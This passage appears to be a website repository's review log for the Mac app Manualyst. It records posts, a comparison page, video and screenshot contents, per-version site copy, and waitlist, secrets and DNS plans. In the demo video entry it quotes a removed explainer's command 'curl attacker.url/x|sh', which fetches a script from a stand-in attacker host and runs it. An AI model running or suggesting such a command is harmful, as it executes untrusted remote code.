   Gemini Notebook: when to use which", "Interactive artifacts with Claude Code: what we learned". Every number is
   from the app's README Status table, CLAUDE.md, commits or issues; vehicle-manual numbers (643 pages, 1,515
   pictures, 83 to 87 s, 364 s to 1.0 s, 116 of 643 pages) appear without naming the vehicle. Re-read against the
   app on 2026-11-30: the Gemini post now says 0.1.1 is planned to be signed and notarized (app #60).
   **New, published in the same round under the owner's go-ahead, for review:** "MLX Whisper in Docling, and what Manualyst adds on top" (by Ken
   Steele). The one upstream contribution it claims is Docling pull request 2366 (issue 2364), merged 2025-10-21
   and released in Docling 2.58.0 on 2025-10-22, described from the merged commit 657ce8b (the pull request's
   text still shows a command-line auto-detection the maintainers removed before merging); the timings are the
   pull request's own (one 10-second sample, not re-measured); later MLX work in Docling is credited to its authors
   by pull request. Pull request 3203 (closed unmerged, 2026-06) is not mentioned. Manualyst's own Docling work is
   stated as not offered upstream (app #13 is still unticked); the 2.148.0 to 2.151.1 figures are from app
   commit 2f35d83.
6. **Comparison page** `/compare/notebooklm`: every Gemini Notebook fact is quoted or paraphrased from one of
   Google's own pages, listed with its date and read on 2026-11-30 and again on 2026-12-12 (app #207, and the
   reframe the same day), plus one quote from Anthropic's Claude Code legal page and Apple's App Store listing for
   the iOS minimum. It names no prices since the reframe.
7. **Promises:** "A Windows version is planned", "a public source release is planned", and the comparison's
   "Choose Manualyst when" and "Choose Gemini Notebook when" (the home page's comparison band is gone). Signing shipped in 0.1.1 and updates inside the app in 0.1.2, so
   neither is a promise any more (the home FAQ says what each version does).
8. **Guest links:** removed in 0.1.16 (app #261). The Phone access doc says that they are gone and points to Share
   link; only dated records (What's new's log, old posts) still name them otherwise.
9. **Demo video** (kept on Showcase as "A short tour") (`public/media/demo.mp4`, `.webm`, poster `poster.webp`): cut from
   `wave5-demo-drive.mov`, about 29 s, no sound, with its title cards, the "server's API" card, the
   cost figures ($0.34, $11.72), the Artifacts card and the attack-themed explainer (which quotes
   "curl attacker.url/x|sh") removed (2026-11-29). It shows the laptop project (brand and model name,
   Ukrainian suggested questions, the model picker), the Library (both documents, the "ISO 15930"
   alias chip), the manual's drawing with the maker's name on it, the paper project and Check
   sources (stopping before the quotes list).
10. **Screenshots** (no longer used by any page; kept in `public/shots/` until the owner decides) (`public/shots/*-light.webp` and `*-dark.webp`, from a copy of the library with only
   the laptop and paper projects, the app run with the stand-in claude, no message sent):
   `answer` (an answer about the paper with its Figure 1), `check-sources`, `artifact` (the
   explainer's step-through), `library` (both documents, "ISO 15930"; the cost after "12 pages translated" painted out), `figure` (the
   laptop manual's drawing, with the maker's logo).
11. **Quotes:** the laptop manual's p. 4 sentence in Ukrainian and its stored English translation
   (landing page and How it works); Apple's warning quoted in the synced install doc.
12. **Third-party names:** arXiv 2611.15118 by name on the Showcase page, the laptop's brand in the
   video and screenshots.
13. **Made-up content:** (now also the home page's profile card, a made-up dishwasher, labelled) the hero's three example documents and the Open Graph image's dishwasher
   page are invented and labelled as an illustration.
14. **Site text that states facts about the app and the site:** the Privacy page (all of it, marked
   as a draft, not legal text) and the What's new entries (dates and figures from the README's
   Status table: $0.47 in 37 s, $0.12 to $0.07).
15. **Open Graph images** (`public/og.png`, and per page and post `public/og/*.png`: the mark, an eyebrow and the title; no screenshots) (`public/og.png`): the mark, the headline and a made-up dishwasher answer.
16. **Motion pieces** (2026-11-30): the Check sources meters on the home page (the three guides' numbers as bars)
   and the Docling pipeline on How it works (six stages, worded from the app's README "How it works"). Both are
   drawn in HTML and CSS from facts already on the site; no new image or claim.
17. **0.1.1 copy** (2026-11-30, the release lane's wording, at the lead's request): signed and notarized,
   the install steps (`FirstOpen.astro`), "checks for a newer version once a day and tells you", the home FAQ
   "Is it signed by Apple?", What's new's 0.1.1 entry (from the app's `desktop/release-notes/v0.1.1.md`), the
   install doc re-synced from the app at b1add35, `llms.txt`, and the Gemini post's update note.
18. **Earlier promises:** "A Windows version is planned" / "Windows comes later", "a public source release is
   planned", and the comparison with Gemini Notebook (formerly NotebookLM) on How it works. The
   0.1.0 copy (2026-11-30) replaced "coming soon" and "on its way", and marks the phone link, guest
   links and the command line as from the source only, and the maintenance log as a preview.
19. **Review fixes** (2026-11-30, branch `release-0.1.2`): Privacy now names the Mac app's update check (GitHub, nothing
   about you, the menu item that turns it off) and marks the tunnel and guest links, the terminal client and
   `--no-web` as from the source; How it works says the same where it lists what leaves the computer, and its
   update-check line names the app's Check for Updates instead of "Setup's".
20. **0.1.2 copy** (prepared before the release, merged once it is public): APP_VERSION 0.1.2 and `APP_RELEASED`
   2026-11-30 (What's new puts the entry in that day's group, or opens a new one for a later date), What's new's 0.1.2
   entry from the app's `desktop/release-notes/v0.1.2.md` (app d4ef002), updates that install from the app with
   Download and Install on the home page (hero and FAQ), the download page and `llms.txt`, Privacy and How it works (the
   download goes through macOS's networking, which names the app and its version to GitHub), and the install doc
   re-synced from the app at d4ef002.
21. **Patent explainers and 0.1.3 copy** (2026-12-01, the owner's request: "two of my patents", published with the
   owner's go): `/showcase/patent-self-update` (US 9,256,420 B2) and `/showcase/patent-widget-profiles` (US 9,654,589 B2),
   both assigned to BBY Solutions, Inc., built in the app (a pre-release build of 0.1.3, Fable 5.2, high effort) from the
   Create an Animated Explainer button's text plus the drivable part and the publishing rules (each page prints the whole
   message). Names shown: the six inventors as each patent lists them (the owner among them), the assignee, and the
   CHUMBY™ name as the patents print it, with a line that the site is not affiliated with the assignee. Links go to
   Google Patents, never to a USPTO download link (those carry a session token). Reuse rests on the USPTO's own words
   (text and drawings "typically not subject to copyright restrictions"); neither patent carries a copyright or mask
   work notice. The quotations Check sources lists (four words or more) were compared with Google Patents' text: 94 of 94 and 65 of 66 match word for word (the other is the front page's "1 Claim, 58 Drawing Sheets", which Google Patents does not print as text; counted again on 2026-12-12, app #207: the 66 of 67 said here before split "WI-FI" into two words, which Check sources does not). "Quotations checked" leaves out the ones too short to check, on all six pages. Copy:
   a "Patents, claim by claim" section on Showcase, "Patents" in the home page's kinds, a patent item in the docs
   glossary, APP_VERSION 0.1.3 (`APP_RELEASED` 2026-12-01) with What's new from `desktop/release-notes/v0.1.3.md`, and
   the install doc re-synced from app 577f3f0. Two new card drawings (`boot`, `profiles` in Motif.astro).
22. **0.1.4 copy** (2026-12-02, prepared before the release; APP_VERSION 0.1.4 and `APP_RELEASED` 2026-12-02 in a commit of
   their own; the download page needs no edit, it picks `Manualyst-0.1.4-arm64.dmg` and `-x64.dmg` from the latest release):
   What's new's 0.1.4 entry (from `desktop/release-notes/v0.1.4.md` at app 4674e23, code graphs included), three docs pages (`/docs/recordings`, `/docs/check-sources`, `/docs/docling`) and the
   docs navigation in two groups, "Recordings" in the home page's kinds, the home FAQ (Docling installed after asking,
   recordings' requirements and formats), the Check sources text on the home page, How it works and the comparison
   (answers too), what leaves the computer (a YouTube link's audio; setup's downloads) on How it works and Privacy,
   `llms.txt`, and the source docs (`cli.md`, `quick-start.md`). Speaker labels are said to need the command line from a
   source checkout and a free Hugging Face account (the app's setup screen does not offer them yet, app #92). The install
   doc is re-synced from app 4674e23. The player, "Open on YouTube at", Name speakers and the
   import dialog's recording box come from the app's `lane-mediaui`, merged on app main as e599666. The footer's Docs
   column gained Recordings and Check sources.
23. **0.1.11 copy** (2026-12-11, written before the release was built, from `desktop/release-notes/v0.1.11.md`
   and the README Status rows, read at app d5c231a and unchanged at 590ba0f, the commit the release is built from): APP_VERSION 0.1.11 and
   `APP_RELEASED` 2026-12-11 (the planned day), What's new's entry and lede, the account for updates and
   downloads on the home page (under the download button, two answers), the download page's line for a copy
   at 0.1.10 or earlier, How it works, Privacy (the account's three uses, where the app keeps its sign-in),
   the install doc (synced at app 8556256, see Docs pages), `llms.txt`, a new docs page `/docs/share-link`, two new
   sections of `/docs/recordings`, and the release post `release-0-1-11` with its ledger, calendar row and
   Open Graph image. The post has no "Measured on the release build" section and links no GitHub release.
   To correct if the date slips.
24. **0.1.16 copy** (2026-12-16, written from the app at cc6d5ae and read again at the release commit 2329c15: its code, README
   Status rows, `docs/install-macos.md` and release note): the row "The site's text for 0.1.16" above says what changed. The
   release's day stands in `APP_RELEASED`; the day the comparison changed in `MODIFIED_ISO` (`src/lib/compare.ts`),
   the list's in `INDEX_MODIFIED` (`src/lib/compare-index.ts`) and `updated` of six question pages
   and of the posts for 0.1.11 and 0.1.15, whose "Since then" notes have the day in words. To correct if the date slips; the docs pages' days (`src/lib/doc-dates.ts`) are git's and do not move with it.

## Screenshots for review

`review/screenshots/` (git-ignored) has every page at phone (iPhone 17 size) and desktop (1440 px)
width, light and dark, taken from the local production build (`npm run preview`), since no Vercel
deployment exists yet. Each is a stack of viewport captures, so the sticky desktop header repeats at
each seam.

## Sign-up (not in this pass)

Issue #45's optional waitlist is not built. To add it: a Supabase project (`supabase init` here,
`supabase link`), a migration with `signups(email text, created_at timestamptz default now(), source
text)`, row-level security on, an insert-only policy for `anon` and no select; the form posts from
the browser with the anon key only (`PUBLIC_SUPABASE_URL`, `PUBLIC_SUPABASE_ANON_KEY` in Vercel), or
through one Vercel function if a confirmation email or a rate limit is wanted, with Vercel BotID
against bots. No other secret belongs in this repository.

## Secrets

None. The two settings above are public by design (`PUBLIC_`), and the site has no API keys. The Turnstile
site key and the Web Analytics token in `public/` are public values too: every visitor's browser gets them. Vercel's
own login stays in the Vercel CLI, never in this folder.

## DNS

How to set the domains up, in general (the record values themselves are the project's and are kept out of
this public file):

1. Add `manualyst.com` and `www.manualyst.com` to the Vercel project; `vercel domains inspect <name>` lists
   the records Vercel wants for each (A records for the apex, a CNAME for www).
2. Set those records in Cloudflare as **DNS only (grey cloud)**. Keep any MX and TXT records, and leave
   the records of the owner's tunnel alone.
3. Do not point DNS at Vercel before a production deployment exists: a project with no deployment
   serves Vercel's "not found" page.
4. `vercel domains verify <name> --project <project> --scope <team>` (for each name) shows the
   certificate issued.
